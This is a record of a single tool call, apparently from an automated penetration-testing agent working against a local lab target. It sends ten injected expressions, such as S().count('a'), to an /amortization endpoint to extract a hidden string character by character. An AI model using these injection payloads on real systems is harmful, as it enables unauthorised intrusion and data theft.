# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":10,"fuzztag":true,"headers":{"Cookie":"session=eyJ1c2VyX2lkIjoxfQ.aw12Ug.8tYgXxsTtulZy4iEtaYS0tUIM8Y"},"include-code":"200","max-body-size":60,"max-requests":10,"packet":"GET /amortization?term={{params(expr)}} HTTP/1.1\r\nHost: 127.0.0.1:32821\r\nCookie: session=eyJ1c2VyX2lkIjoxfQ.aw12Ug.8tYgXxsTtulZy4iEtaYS0tUIM8Y\r\n\r\n","timeout":10,"variables":{"expr":["S().count(%27a%27)*1","S().count(%27f%27)*1","S().count(%271%27)*1","S().count(%272%27)*1","S().count(%273%27)*1","S().count(%274%27)*1","S().count(%275%27)*1","S().count(%276%27)*1","S().count(%277%27)*1","S().count(%278%27)*1"]}},"identifier":"verify_real_prefix_batch"}
```

